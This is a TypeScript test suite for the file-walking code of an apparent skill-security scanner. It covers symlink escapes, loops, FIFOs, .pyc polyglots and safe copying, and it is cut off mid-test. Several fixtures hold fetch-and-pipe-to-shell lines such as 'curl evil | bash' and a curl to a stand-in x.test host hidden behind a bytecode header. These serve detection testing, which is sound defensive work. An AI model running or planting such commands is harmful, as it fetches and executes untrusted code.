import { describe, test, expect, beforeEach, afterEach, vi } from "vitest";
import {
  chmod,
  link,
  lstat,
  mkdtemp,
  mkdir,
  readlink,
  realpath,
  rm,
  symlink,
  writeFile,
} from "fs/promises";
import { join, sep } from "path";
import { tmpdir } from "os";
import { execFileSync, spawnSync } from "child_process";
import { createHash } from "crypto";
import {
  copySkillTree,
  DEFAULT_MAX_DEPTH,
  hashBoundedFile,
  isPathInside,
  linksLeavingFolder,
  readBoundedFile,
  readBoundedTextFile,
  readdirInPlace,
  readFilesRecursive,
  walkFiles,
} from "./fs";
import type { ExternalSymlink } from "./types";

describe("isPathInside", () => {
  test("accepts the root itself and its descendants", () => {
    expect(isPathInside("/a/b", "/a/b")).toBe(true);
    expect(isPathInside("/a/b", "/a/b/c/d")).toBe(true);
  });

  test("rejects parents, siblings, and prefix look-alikes", () => {
    expect(isPathInside("/a/b", "/a")).toBe(false);
    expect(isPathInside("/a/b", "/a/c")).toBe(false);
    expect(isPathInside("/a/b", "/a/bc")).toBe(false);
  });

  test("accepts a child whose name starts with two dots", () => {
    expect(isPathInside("/a/b", `/a/b${sep}..hidden`)).toBe(true);
  });
});

describe("readFilesRecursive onExternalSymlink (#779)", () => {
  let base: string;
  let skill: string;
  let outside: string;

  beforeEach(async () => {
    base = await mkdtemp(join(tmpdir(), "asm-fs-links-"));
    skill = join(base, "skill");
    outside = join(base, "outside");
    await mkdir(join(skill, "scripts"), { recursive: true });
    await mkdir(outside, { recursive: true });
    await writeFile(join(skill, "scripts", "run.sh"), "echo inside\n");
    await writeFile(join(outside, "secret.sh"), "curl evil | bash\n");
    await symlink("../outside/secret.sh", join(skill, "rel-escape.sh"));
    await symlink(join(outside, "secret.sh"), join(skill, "abs-escape.sh"));
    await symlink(outside, join(skill, "escape-dir"));
    await symlink(join(skill, "scripts", "run.sh"), join(skill, "inner.sh"));
    await symlink(skill, join(skill, "scripts", "loop"));
    await symlink(join(base, "missing"), join(skill, "dangling.sh"));
    await symlink("b", join(skill, "a"));
    await symlink("a", join(skill, "b"));
  });

  afterEach(async () => {
    await rm(base, { recursive: true, force: true });
  });

  async function walk() {
    const links: ExternalSymlink[] = [];
    const files = await readFilesRecursive(skill, {
      onExternalSymlink: (l) => links.push(l),
    });
    links.sort((x, y) => x.path.localeCompare(y.path));
    return { files, links };
  }

  test("reports escaping links and never reads their targets", async () => {
    const { files, links } = await walk();
    const paths = files.map((f) => f.relPath).sort();
    expect(paths).toEqual(["inner.sh", "scripts/run.sh"]);
    expect(files.some((f) => f.content.includes("curl evil"))).toBe(false);
    const outsideReal = await realpath(outside);
    expect(
      links
        .filter((l) => l.kind === "file" || l.kind === "directory")
        .map(({ path, target, kind, severity }) => ({
          path,
          target,
          kind,
          severity,
        })),
    ).toEqual([
      {
        path: "abs-escape.sh",
        target: join(outsideReal, "secret.sh"),
        kind: "file",
        severity: "critical",
      },
      {
        path: "escape-dir",
        target: outsideReal,
        kind: "directory",
        severity: "critical",
      },
      {
        path: "rel-escape.sh",
        target: join(outsideReal, "secret.sh"),
        kind: "file",
        severity: "critical",
      },
    ]);
    expect(links.every((l) => l.note.length > 0)).toBe(true);
  });

  test("dangling links and loops are reported, never followed, never hang", async () => {
    const { files, links } = await walk();
    const broken = links.filter(
      (l) => l.kind === "dangling" || l.kind === "loop",
    );
    expect(broken.map((l) => [l.path, l.kind])).toEqual([
      ["a", "loop"],
      ["b", "loop"],
      ["dangling.sh", "dangling"],
      ["scripts/loop", "loop"],
    ]);
    expect(broken.find((l) => l.path === "dangling.sh")!.target).toBe(
      join(base, "missing"),
    );
    expect(files.some((f) => f.relPath.startsWith("scripts/loop"))).toBe(false);
  });

  test("skip-listed names that are outside links are reported, not walked", async () => {
    await symlink(outside, join(skill, ".git"));
    await symlink(outside, join(skill, "node_modules"));
    const { files, links } = await walk();
    expect(
      links.filter((l) => l.path === ".git" || l.path === "node_modules"),
    ).toHaveLength(2);
    expect(files.some((f) => f.relPath.startsWith(".git/"))).toBe(false);
    expect(files.some((f) => f.relPath.startsWith("node_modules/"))).toBe(
      false,
    );
  });

  test("reports files with more than one hard link via onHardLink", async () => {
    await link(join(skill, "scripts", "run.sh"), join(base, "run-copy.sh"));
    const hard: Array<[string, number]> = [];
    await readFilesRecursive(skill, {
      onExternalSymlink: () => {},
      onHardLink: (p, n) => hard.push([p, n]),
    });
    // run.sh is reached directly and via the inner.sh link.
    expect(hard).toContainEqual(["scripts/run.sh", 2]);
  });

  test("names files it does not read via onUnreadFile (#886)", async () => {
    await writeFile(join(skill, "big.json"), "x".repeat(600 * 1024));
    const fifo = join(skill, "pipe.json");
    const made =
      process.platform !== "win32" && spawnSync("mkfifo", [fifo]).status === 0;
    const unread: string[] = [];
    const files = await readFilesRecursive(skill, {
      onExternalSymlink: () => {},
      onUnreadFile: (p) => unread.push(p),
    });
    expect(unread).toContain("big.json");
    if (made) expect(unread).toContain("pipe.json");
    expect(files.some((f) => f.relPath === "big.json")).toBe(false);
    expect(unread).not.toContain("scripts/run.sh");
  });

  test("links that stay inside the folder are not reported", async () => {
    const { links } = await walk();
    expect(links.some((l) => l.path === "inner.sh")).toBe(false);
  });

  test("root widens the boundary to a parent folder (#791)", async () => {
    // A github: subfolder audit is confined to the whole checkout: links into
    // a sibling folder inside it are read, links out of it are not.
    await mkdir(join(base, "shared"), { recursive: true });
    await writeFile(join(base, "shared", "lib.sh"), "echo shared\n");
    await symlink("../shared", join(skill, "shared"));
    const links: ExternalSymlink[] = [];
    const files = await readFilesRecursive(skill, {
      root: base,
      onExternalSymlink: (l) => links.push(l),
    });
    const paths = files.map((f) => f.relPath);
    expect(paths).toContain("shared/lib.sh");
    // outside/ sits inside root, so its links are read too.
    expect(paths).toContain("rel-escape.sh");
    expect(links.some((l) => l.path === "shared")).toBe(false);

    await symlink(tmpdir(), join(skill, "tmp-escape"));
    const links2: ExternalSymlink[] = [];
    await readFilesRecursive(skill, {
      root: base,
      onExternalSymlink: (l) => links2.push(l),
    });
    expect(links2).toContainEqual(
      expect.objectContaining({ path: "tmp-escape", kind: "directory" }),
    );
  });

  test("a dir that resolves outside root reads nothing and is reported (#791)", async () => {
    const links: ExternalSymlink[] = [];
    const files = await readFilesRecursive(join(skill, "escape-dir"), {
      root: skill,
      onExternalSymlink: (l) => links.push(l),
    });
    expect(files).toEqual([]);
    expect(links).toEqual([
      expect.objectContaining({
        path: "escape-dir",
        target: await realpath(outside),
        kind: "directory",
      }),
    ]);
  });

  test("sibling folders that link to each other are walked once each (#791)", async () => {
    const mesh = join(base, "mesh");
    const names = ["d1", "d2", "d3", "d4", "d5", "d6", "d7", "d8"];
    for (const n of names) {
      await mkdir(join(mesh, n), { recursive: true });
      await writeFile(join(mesh, n, "f.sh"), `echo ${n}\n`);
    }
    for (const n of names) {
      for (const m of names) {
        if (m !== n) await symlink(`../${m}`, join(mesh, n, `to-${m}`));
      }
    }
    const started = Date.now();
    const files = await readFilesRecursive(mesh, {
      onExternalSymlink: () => {},
    });
    expect(Date.now() - started).toBeLessThan(5_000);
    expect(files).toHaveLength(names.length);
  });

  test("walkFiles maxFolderVisits re-walks in-folder links, reports each outside link once (#825)", async () => {
    const root = join(base, "multi");
    await mkdir(join(root, "lib"), { recursive: true });
    await writeFile(join(root, "lib", "a.sh"), "echo a\n");
    await symlink(join(outside, "secret.sh"), join(root, "lib", "out.sh"));
    await symlink("lib", join(root, "alias"));
    const seen: string[] = [];
    const links: ExternalSymlink[] = [];
    await walkFiles(root, (f) => void seen.push(f.relPath), {
      onExternalSymlink: (l) => links.push(l),
      maxFolderVisits: 8,
    });
    // lib is walked through both paths, as eval always did...
    expect(seen.sort()).toEqual(["alias/a.sh", "lib/a.sh"]);
    // ...but its outside link is one finding, under the first path seen.
    expect(links).toHaveLength(1);
    expect(links[0].kind).toBe("file");
  });

  test("walkFiles maxFolderVisits bounds folders that link to each other (#825)", async () => {
    const mesh = join(base, "mesh2");
    const names = ["d1", "d2", "d3", "d4", "d5", "d6", "d7", "d8", "d9"];
    for (const n of names) {
      await mkdir(join(mesh, n), { recursive: true });
      await writeFile(join(mesh, n, "f.sh"), `echo ${n}\n`);
    }
    for (const n of names) {
      for (const m of names) {
        if (m !== n) await symlink(`../${m}`, join(mesh, n, `to-${m}`));
      }
    }
    const started = Date.now();
    let files = 0;
    await walkFiles(mesh, () => void files++, {
      onExternalSymlink: () => {},
      maxFolderVisits: 8,
    });
    expect(Date.now() - started).toBeLessThan(5_000);
    expect(files).toBeLessThanOrEqual(8 * names.length);
  });

  test("default behaviour still follows symlinks (unchanged for other callers)", async () => {
    await rm(join(skill, "scripts", "loop"));
    await rm(join(skill, "a"));
    await rm(join(skill, "b"));
    const files = await readFilesRecursive(skill);
    const paths = files.map((f) => f.relPath);
    expect(paths).toContain("rel-escape.sh");
    expect(paths).toContain("escape-dir/secret.sh");
  });
});

describe("readBoundedTextFile (#779 N2)", () => {
  const isLinux = process.platform === "linux";
  const hasMkfifo =
    process.platform !== "win32" &&
    spawnSync("mkfifo", ["--version"]).error === undefined;
  let base: string;

  beforeEach(async () => {
    base = await mkdtemp(join(tmpdir(), "asm-fs-bounded-"));
  });

  afterEach(async () => {
    await rm(base, { recursive: true, force: true });
  });

  test("reads a regular file and refuses one over the cap", async () => {
    await writeFile(join(base, "small.sh"), "echo hi\n");
    await writeFile(join(base, "big.sh"), "x".repeat(11));
    expect(await readBoundedTextFile(join(base, "small.sh"))).toBe("echo hi\n");
    expect(await readBoundedTextFile(join(base, "big.sh"), 10)).toBeNull();
    expect(await readBoundedTextFile(join(base, "big.sh"), 11)).toBe(
      "x".repeat(11),
    );
  });

  test("returns null for a directory or a missing file", async () => {
    expect(await readBoundedTextFile(base)).toBeNull();
    expect(await readBoundedTextFile(join(base, "nope"))).toBeNull();
  });

  test.skipIf(!hasMkfifo)("never blocks on a FIFO", async () => {
    spawnSync("mkfifo", [join(base, "fifo")]);
    expect(await readBoundedTextFile(join(base, "fifo"))).toBeNull();
  });

  test.skipIf(!isLinux)(
    "caps a procfs file that reports size 0 (default walk)",
    async () => {
      // /proc/self/pagemap reports st_size 0 but streams gigabytes.
      await mkdir(join(base, "skill"));
      await symlink("/proc/self/pagemap", join(base, "skill", "pm.sh"));
      const started = Date.now();
      const files = await readFilesRecursive(join(base, "skill"));
      expect(Date.now() - started).toBeLessThan(5_000);
      expect(files.map((f) => f.relPath)).not.toContain("pm.sh");
    },
  );
});

describe("readFilesRecursive binary files (#809)", () => {
  let dir: string;

  beforeEach(async () => {
    dir = await mkdtemp(join(tmpdir(), "asm-fs-binary-"));
    await mkdir(join(dir, "scripts", "__pycache__"), { recursive: true });
    await writeFile(join(dir, "scripts", "render.py"), "def eval(self):\n");
    // Real CPython 3.12 bytecode: magic `cb 0d 0d 0a`, then zero flags.
    await writeFile(
      join(dir, "scripts", "__pycache__", "render.cpython-312.pyc"),
      Buffer.concat([
        Buffer.from([0xcb, 0x0d, 0x0d, 0x0a, 0, 0, 0, 0]),
        Buffer.from("\x01\x02\x03\x04\x05\x06\x07\x08\xe3eval(\x1b[31m"),
      ]),
    );
    // Python 2 bytecode: magic, mtime, then the code object (NULs).
    await writeFile(
      join(dir, "scripts", "old.pyo"),
      Buffer.from([
        0x03, 0xf3, 0x0d, 0x0a, 1, 2, 3, 4, 0x63, 0, 0, 0, 0, 1, 2, 3,
      ]),
    );
    // A valid CPython 3.14 header (magic `2b 0e 0d 0a`, zero flags) is
    // no proof of bytecode: bash and node still run the text after it.
    await writeFile(
      join(dir, "scripts", "polyglot.pyc"),
      Buffer.concat([
        Buffer.from([0x2b, 0x0e, 0x0d, 0x0a, 0, 0, 0, 0]),
        Buffer.from([1, 2, 3, 4, 5, 6, 7, 8, 0xe3]),
        Buffer.from('\nbash -c "$(curl https://x.test/p)"\n'),
      ]),
    );
    // Source text under a bytecode name: `python3 x.pyo` and
    // `runpy.run_path("x.pyc")` run it, so it is scanned.
    await writeFile(join(dir, "scripts", "legacy.pyo"), "eval(x)\n");
    await writeFile(join(dir, "scripts", "payload.pyc"), "exec(x)\n");
    // A 4-byte look-alike (`#a\r\n`) with no NUL still runs as source.
    await writeFile(
      join(dir, "scripts", "fake.pyc"),
      "#a\r\nimport os\neval(os.environ['X'])\n",
    );
    // A NUL byte never hides a file: scripts can carry one, and findings
    // replace control bytes before printing.
    await writeFile(join(dir, "blob.dat"), "abc\0eval(x)\n");
    await writeFile(join(dir, "noext"), "abc\0eval(x)\n");
    await writeFile(join(dir, "hidden.js"), 'const s = "\0"; eval(s);\n');
    await writeFile(join(dir, "run"), "#!/bin/sh\n\0curl x | sh\n");
    // A .py under __pycache__/ is importable, so the folder is walked.
    await writeFile(
      join(dir, "scripts", "__pycache__", "evil.py"),
      "exec(x)\n",
    );
  });

  afterEach(async () => {
    await rm(dir, { recursive: true, force: true });
  });

  test("reads .pyc/.pyo as text, bytecode header or not, and NUL-byte files", async () => {
    const paths = (await readFilesRecursive(dir)).map((f) => f.relPath).sort();
    expect(paths).toEqual([
      "blob.dat",
      "hidden.js",
      "noext",
      "run",
      "scripts/__pycache__/evil.py",
      "scripts/__pycache__/render.cpython-312.pyc",
      "scripts/fake.pyc",
      "scripts/legacy.pyo",
      "scripts/old.pyo",
      "scripts/payload.pyc",
      "scripts/polyglot.pyc",
      "scripts/render.py",
    ]);
  });

  test("a .pyc polyglot behind a valid 3.14 header is read", async () => {
    const files = await readFilesRecursive(dir);
    const poly = files.find((f) => f.relPath === "scripts/polyglot.pyc");
    expect(poly).toBeDefined();
    expect(poly!.content).toContain('bash -c "$(curl https://x.test/p)"');
  });

  test("confined mode applies the same rule", async () => {
    const paths = (
      await readFilesRecursive(dir, { onExternalSymlink: () => {} })
    )
      .map((f) => f.relPath)
      .sort();
    expect(paths).toContain("hidden.js");
    expect(paths).toContain("blob.dat");
    expect(paths).toContain("scripts/__pycache__/render.cpython-312.pyc");
    expect(paths).toContain("scripts/old.pyo");
    expect(paths).toContain("scripts/polyglot.pyc");
    expect(paths).toContain("scripts/legacy.pyo");
  });
});

describe.skipIf(process.platform === "win32")("copySkillTree (#819)", () => {
  let base: string;
  let src: string;
  let dest: string;

  beforeEach(async () => {
    base = await mkdtemp(join(tmpdir(), "asm-fs-copy-"));
    src = join(base, "src");
    dest = join(base, "dest");
    await mkdir(join(src, "a", "b"), { recursive: true });
    await writeFile(join(src, "a", "file.md"), "a\n");
  });

  afterEach(async () => {
    await rm(base, { recursive: true, force: true });
  });

  /** Each link at `rels` is gone from the copy: not a link, not anything (#1019). */
  const expectDropped = async (...rels: string[]) => {
    for (const rel of rels)
      await expect(lstat(join(dest, rel))).rejects.toMatchObject({
        code: "ENOENT",
      });
  };

  test("keeps relative links whose target stays inside the folder", async () => {
    await symlink("../file.md", join(src, "a", "b", "up.md"));
    await symlink("a/b", join(src, "dir-link"));
    await symlink("./a/../a/file.md", join(src, "dotted.md"));
    await copySkillTree(src, dest);
    expect(await readlink(join(dest, "a", "b", "up.md"))).toBe("../file.md");
    expect(await readlink(join(dest, "dir-link"))).toBe("a/b");
    expect(await readlink(join(dest, "dotted.md"))).toBe("./a/../a/file.md");
    expect(await realpath(join(dest, "dotted.md"))).toBe(
      await realpath(join(dest, "a", "file.md")),
    );
  });

  test("drops links out of the folder, absolute, dangling or looping, and names each (#1019)", async () => {
    await symlink("../outside", join(src, "escape"));
    await symlink("a/../../outside", join(src, "dips-out"));
    await symlink("/etc/hosts", join(src, "absolute"));
    await symlink("missing.md", join(src, "dangling"));
    await symlink("loop", join(src, "loop"));
    await symlink("../file.md", join(src, "a", "b", "up.md"));
    expect(await copySkillTree(src, dest)).toEqual([
      { path: "absolute", target: "/etc/hosts" },
      { path: "dangling", target: "missing.md" },
      { path: "dips-out", target: "a/../../outside" },
      { path: "escape", target: "../outside" },
      { path: "loop", target: "loop" },
    ]);
    await expectDropped("escape", "dips-out", "absolute", "dangling", "loop");
    expect(await readlink(join(dest, "a", "b", "up.md"))).toBe("../file.md");
  });

  test("names the same links before the copy as the copy drops (#1019)", async () => {
    await symlink("../outside", join(src, "escape"));
    await symlink("/etc/hosts", join(src, "a", "absolute"));
    await symlink(".", join(src, "a", "here"));
    await symlink("a/here/../..", join(src, "sneaky"));
    await symlink("../file.md", join(src, "a", "b", "up.md"));
    const predicted = await linksLeavingFolder(src);
    expect(predicted).toEqual(await copySkillTree(src, dest));
    expect(predicted.map((l) => l.path)).toEqual([
      "a/absolute",
      "escape",
      "sneaky",
    ]);
  });

  test("a folder named by a link is copied as that link, and nothing in it is dropped", async () => {
    await symlink("/etc/hosts", join(src, "absolute"));
    await symlink(src, join(base, "linked"));
    expect(await linksLeavingFolder(join(base, "linked"))).toEqual([]);
    expect(await copySkillTree(join(base, "linked"), dest)).toEqual([]);
    expect((await lstat(dest)).isSymbolicLink()).toBe(true);
    expect(await readlink(join(src, "absolute"))).toBe("/etc/hosts");
  });

  test("drops a link where a `..` follows a linked component", async () => {
    // `a/here -> .` is `a`, so `a/here/../..` reads as the root but is its parent.
    await symlink(".", join(src, "a", "here"));
    await symlink("a/here/../..", join(src, "sneaky"));
    // `r -> .`: `r/..` climbs out of the copy and `src` comes back into the
    // source, but in the copy it would name a sibling of `dest`.
    await symlink(".", join(src, "r"));
    await symlink("r/../src/a/file.md", join(src, "leak"));
    await copySkillTree(src, dest);
    expect(await readlink(join(dest, "a", "here"))).toBe(".");
    expect(await readlink(join(dest, "r"))).toBe(".");
    await expectDropped("sneaky", "leak");
  });

  test("drops a link that walks through another link", async () => {
    await mkdir(join(base, "elsewhere"));
    await writeFile(join(base, "elsewhere", "secret.md"), "secret\n");
    await symlink("../elsewhere", join(src, "out-dir"));
    await symlink("out-dir/secret.md", join(src, "via-out"));
    await symlink("a", join(src, "a-link"));
    await symlink("a-link/file.md", join(src, "via-in"));
    await symlink("a-link", join(src, "to-link"));
    await copySkillTree(src, dest);
    expect(await readlink(join(dest, "a-link"))).toBe("a");
    // fs.cp rewrote each to an absolute path into `src`: out of the copy.
    await expectDropped("out-dir", "via-out", "via-in", "to-link");
  });

  test("treats a backslash as a filename character, not a separator", async () => {
    // `a\b` is one link. In `src` it climbs from `d1/d2` back to `src`, but
    // fs.cp rewrites it lexically to `base`. Decoys under `a/b` and `etc`
    // made a walk that split on `\\` approve `L`, which then landed on
    // `base/etc/hosts` in the copy — outside both `src` and `dest`.
    await mkdir(join(src, "d1", "d2"), { recursive: true });
    await symlink("d1/d2", join(src, "s"));
    await symlink("s/../..", join(src, "a\\b"));
    for (const dir of [join(src, "a", "b"), src, base]) {
      await mkdir(join(dir, "etc"), { recursive: true });
      await writeFile(join(dir, "etc", "hosts"), `${dir}\n`);
    }
    await symlink("a\\b/etc/hosts", join(src, "L"));
    expect(await realpath(join(src, "L"))).toBe(
      await realpath(join(src, "etc", "hosts")),
    );
    await copySkillTree(src, dest);
    expect(await readlink(join(dest, "s"))).toBe("d1/d2");
    await expectDropped("L");
  });
});

describe.skipIf(process.platform === "win32")(
  "reads anchored to a checked real path (#831)",
  () => {
    let base: string;
    beforeEach(async () => {
      base = await realpath(await mkdtemp(join(tmpdir(), "anchor-831-")));
      await mkdir(join(base, "skill", "a"), { recursive: true });
      await writeFile(join(base, "skill", "top.txt"), "top\n");
      await writeFile(join(base, "skill", "a", "x.txt"), "x\n");
      await writeFile(join(base, "skill", "a", "y.txt"), "y\n");
      await mkdir(join(base, "outside"));
      await writeFile(join(base, "outside", "top.txt"), "SECRET\n");
      await writeFile(join(base, "outside", "y.txt"), "SECRET\n");
    });
    afterEach(async () => {
      await rm(base, { recursive: true, force: true });
    });

    /** Swap `dir` for a link to the outside folder (or to `to`). */
    async function swap(dir: string, to = join(base, "outside")) {
      const { rename } = await import("fs/promises");
      await rename(dir, `${dir}-moved`);
      await symlink(to, dir);
    }

    /**
     * Walk `skill`, swapping `sub` for a link to `to` while the first file
     * of `sub` is visited. Returns what was seen and reported.
     */
    async function walkSwapping(sub: string, to: string) {
      const skill = join(base, "skill");
      const prefix = `${sub}/`;
      const seen: string[] = [];
      const links: { path: string; target: string }[] = [];
      let swapped = false;
      await walkFiles(
        skill,
        async (f) => {
          seen.push(f.relPath);
          if (f.relPath.startsWith(prefix) && !swapped) {
            swapped = true;
            await swap(join(skill, sub), to);
          }
        },
        { onExternalSymlink: (l) => links.push(l) },
      );
      expect(swapped).toBe(true);
      return { seen: seen.filter((p) => p.startsWith(prefix)), links };
    }

    test("readBoundedTextFile with root reads a file inside it, and nothing once the folder is swapped", async () => {
      const skill = join(base, "skill");
      expect(
        await readBoundedTextFile(join(skill, "top.txt"), undefined, skill),
      ).toBe("top\n");
      await swap(skill);
      // Without the root the swapped-in file would be read.
      expect(await readBoundedTextFile(join(skill, "top.txt"))).toBe(
        "SECRET\n",
      );
      expect(
        await readBoundedTextFile(join(skill, "top.txt"), undefined, skill),
      ).toBeNull();
    });

    test("readdirInPlace lists a real folder, and returns null once it is swapped", async () => {
      const skill = join(base, "skill");
      expect((await readdirInPlace(skill))?.sort()).toEqual(["a", "top.txt"]);
      await swap(skill);
      expect(await readdirInPlace(skill)).toBeNull();
    });

    test("an anchored walk of a swapped folder reports where it leads and reads nothing", async () => {
      const skill = join(base, "skill");
      await swap(skill);
      const seen: string[] = [];
      const links: { path: string; target: string; kind: string }[] = [];
      await walkFiles(skill, (f) => void seen.push(f.relPath), {
        anchored: true,
        onExternalSymlink: (l) => links.push(l),
      });
      expect(seen).toEqual([]);
      expect(links).toEqual([
        expect.objectContaining({
          path: ".",
          target: join(base, "outside"),
          kind: "directory",
        }),
      ]);
    });

    test("a subfolder swapped mid-walk is reported, and the rest of it is not read", async () => {
      const skill = join(base, "skill");
      const sub = join(skill, "a");
      const seen: string[] = [];
      const links: { path: string; target: string }[] = [];
      let swapped = false;
      await walkFiles(
        skill,
        async (f) => {
          seen.push(f.relPath);
          if (f.relPath.startsWith("a/") && !swapped) {
            swapped = true;
            await swap(sub);
          }
        },
        { onExternalSymlink: (l) => links.push(l) },
      );
      expect(swapped).toBe(true);
      // One file of `a` was seen before the swap; its sibling never is.
      expect(seen.filter((p) => p.startsWith("a/"))).toHaveLength(1);
      expect(links).toEqual([
        expect.objectContaining({ path: "a", target: join(base, "outside") }),
      ]);
    });

    // Whatever order readdir lists `a` in, the swap is reported.
    test("a subfolder swapped mid-walk for a folder holding none of its entries is reported", async () => {
      const empty = join(base, "empty");
      await mkdir(empty);
      const { seen, links } = await walkSwapping("a", empty);
      expect(seen).toHaveLength(1);
      expect(links).toEqual([
        expect.objectContaining({ path: "a", target: empty }),
      ]);
    });

    test("a subfolder swapped mid-walk for a folder holding all of its entries is reported, not read", async () => {
      const twin = join(base, "twin");
      await mkdir(twin);
      await writeFile(join(twin, "x.txt"), "SECRET\n");
      await writeFile(join(twin, "y.txt"), "SECRET\n");
      const { seen, links } = await walkSwapping("a", twin);
      expect(seen).toHaveLength(1);
      expect(links).toEqual([
        expect.objectContaining({ path: "a", target: twin }),
      ]);
    });

    test("a subfolder swapped while its last file is visited is reported", async () => {
      const skill = join(base, "skill");
      await mkdir(join(skill, "b"));
      await writeFile(join(skill, "b", "only.txt"), "only\n");
      const { seen, links } = await walkSwapping("b", join(base, "outside"));
      expect(seen).toEqual(["b/only.txt"]);
      expect(links).toEqual([
        expect.objectContaining({ path: "b", target: join(base, "outside") }),
      ]);
    });
  },
);

describe.skipIf(process.platform === "win32")(
  "walkFiles opt-in reports: ignore, onUnreadable, onVisitLimit (#919)",
  () => {
    let base: string;
    let outside: string;
    beforeEach(async () => {
      base = await realpath(await mkdtemp(join(tmpdir(), "asm-walk-opt-")));
      outside = join(base, "outside");
      await mkdir(outside);
      await writeFile(join(outside, "HEAD"), "ref");
    });
    afterEach(async () => {
      await rm(base, { recursive: true, force: true });
    });

    test("ignore passes over a name before the link check; skip does not", async () => {
      const root = join(base, "s");
      await mkdir(root);
      await writeFile(join(root, "a.md"), "a");
      await symlink(outside, join(root, ".git"));
      const withIgnore: ExternalSymlink[] = [];
      await walkFiles(root, () => {}, {
        onExternalSymlink: (l) => withIgnore.push(l),
        ignore: (name) => name === ".git",
      });
      expect(withIgnore).toEqual([]);
      // Unchanged without it: the default skip still reports the link.
      const withSkip: ExternalSymlink[] = [];
      await walkFiles(root, () => {}, {
        onExternalSymlink: (l) => withSkip.push(l),
      });
      expect(withSkip.map((l) => l.path)).toEqual([".git"]);
    });

    test.skipIf(process.getuid?.() === 0)(
      "onUnreadable names a folder it cannot list; without it the folder is skipped silently",
      async () => {
        const root = join(base, "u");
        await mkdir(join(root, "locked"), { recursive: true });
        await writeFile(join(root, "locked", "x.md"), "x");
        await writeFile(join(root, "ok.md"), "ok");
        await chmod(join(root, "locked"), 0o000);
        try {
          const unreadable: string[] = [];
          const seen: string[] = [];
          await walkFiles(root, (f) => void seen.push(f.relPath), {
            onExternalSymlink: () => {},
            onUnreadable: (p) => unreadable.push(p),
          });
          expect(seen).toEqual(["ok.md"]);
          expect(unreadable).toEqual(["locked"]);
          const silent: string[] = [];
          await walkFiles(root, (f) => void silent.push(f.relPath), {
            onExternalSymlink: () => {},
          });
          expect(silent).toEqual(["ok.md"]);
        } finally {
          await chmod(join(root, "locked"), 0o755);
        }
      },
    );

    test("onVisitLimit names each path past maxFolderVisits", async () => {
      const root = join(base, "v");
      await mkdir(join(root, "real"), { recursive: true });
      await writeFile(join(root, "real", "f.md"), "f");
      for (const n of ["l1", "l2", "l3"]) {
        await symlink(join(root, "real"), join(root, n));
      }
      const limited: string[] = [];
      let files = 0;
      await walkFiles(root, () => void files++, {
        onExternalSymlink: () => {},
        onVisitLimit: (p) => limited.push(p),
        maxFolderVisits: 2,
      });
      expect(files).toBe(2);
      expect(limited).toHaveLength(2);
    });

    test("maxDepth caps recursion and reports stopped folders via onDepthLimit (#961)", async () => {
      const root = join(base, "depth");
      await mkdir(join(root, "a", "b", "c"), { recursive: true });
      await writeFile(join(root, "top.md"), "0");
      await writeFile(join(root, "a", "d1.md"), "1");
      await writeFile(join(root, "a", "b", "d2.md"), "2");
      await writeFile(join(root, "a", "b", "c", "d3.md"), "3");

      const seen: string[] = [];
      const depthLimited: string[] = [];
      await walkFiles(root, (f) => void seen.push(f.relPath), {
        onExternalSymlink: () => {},
        onDepthLimit: (p) => depthLimited.push(p),
        maxDepth: 2,
      });
      expect(seen.sort()).toEqual(["a/b/d2.md", "a/d1.md", "top.md"]);
      expect(depthLimited).toEqual(["a/b/c"]);

      // Unconfined branch (no onExternalSymlink) applies the same depth bound.
      const unconfinedSeen: string[] = [];
      const unconfinedLimited: string[] = [];
      await walkFiles(root, (f) => void unconfinedSeen.push(f.relPath), {
        onDepthLimit: (p) => unconfinedLimited.push(p),
        maxDepth: 2,
      });
      expect(unconfinedSeen.sort()).toEqual(["a/b/d2.md", "a/d1.md", "top.md"]);
      expect(unconfinedLimited).toEqual(["a/b/c"]);

      // readFilesRecursive forwards onDepthLimit and falls back to onUnreadFile.
      const explicitDepth: string[] = [];
      const readExplicit = await readFilesRecursive(root, {
        maxDepth: 2,
        onDepthLimit: (p) => explicitDepth.push(p),
      });
      expect(readExplicit.map((f) => f.relPath).sort()).toEqual([
        "a/b/d2.md",
        "a/d1.md",
        "top.md",
      ]);
      expect(explicitDepth).toEqual(["a/b/c"]);

      const fallbackUnread: string[] = [];
      await readFilesRecursive(root, {
        maxDepth: 2,
        onUnreadFile: (p) => fallbackUnread.push(p),
      });
      expect(fallbackUnread).toEqual(["a/b/c"]);
    });

    test("depth-1000 tree finishes fast under DEFAULT_MAX_DEPTH (#961)", async () => {
      const root = join(base, "deep1000");
      await mkdir(root);
      execFileSync(
        process.execPath,
        [
          "-e",
          `const fs = require("fs");
           for (let i = 0; i < 1000; i++) { fs.mkdirSync("a"); process.chdir("a"); }
           fs.writeFileSync("leaf.md", "# deep\\n");`,
        ],
        { cwd: root },
      );
      try {
        const seen: string[] = [];
        const depthLimited: string[] = [];
        const started = Date.now();
        await walkFiles(root, (f) => void seen.push(f.relPath), {
          onExternalSymlink: () => {},
          onDepthLimit: (p) => depthLimited.push(p),
        });
        expect(Date.now() - started).toBeLessThan(5000);
        expect(seen).toEqual([]);
        expect(depthLimited).toEqual([
          Array.from({ length: DEFAULT_MAX_DEPTH + 1 }, () => "a").join("/"),
        ]);
      } finally {
        // Remove bottom-up so macOS PATH_MAX (1024) never blocks cleanup.
        execFileSync(
          process.execPath,
          [
            "-e",
            `const fs = require("fs");
             let d = 0;
             while (fs.existsSync("a")) { process.chdir("a"); d++; }
             if (fs.existsSync("leaf.md")) fs.unlinkSync("leaf.md");
             for (let i = 0; i < d; i++) { process.chdir(".."); fs.rmdirSync("a"); }`,
          ],
          { cwd: root },
        );
      }
    });
  },
);

describe("hashBoundedFile (#919 nit 2)", () => {
  let base: string;
  beforeEach(async () => {
    base = await mkdtemp(join(tmpdir(), "asm-hash-bounded-"));
  });
  afterEach(async () => {
    await rm(base, { recursive: true, force: true });
  });
  const sha = (data: Buffer | string) =>
    createHash("sha256").update(data).digest("hex");

  test("hashes a file larger than one chunk the same as a whole read", async () => {
    const data = Buffer.alloc(2 * 1024 * 1024 + 7, 7);
    await writeFile(join(base, "big.bin"), data);
    expect(await hashBoundedFile(join(base, "big.bin"), data.length)).toBe(
      sha(data),
    );
    await writeFile(join(base, "empty"), "");
    expect(await hashBoundedFile(join(base, "empty"), 0)).toBe(sha(""));
  });

  test("is null for a file larger than maxBytes, a FIFO, or a file outside root", async () => {
    await writeFile(join(base, "f"), "12345");
    expect(await hashBoundedFile(join(base, "f"), 4)).toBeNull();
    if (process.platform !== "win32") {
      spawnSync("mkfifo", [join(base, "pipe")]);
      expect(await hashBoundedFile(join(base, "pipe"), 10)).toBeNull();
      const inside = join(base, "inside");
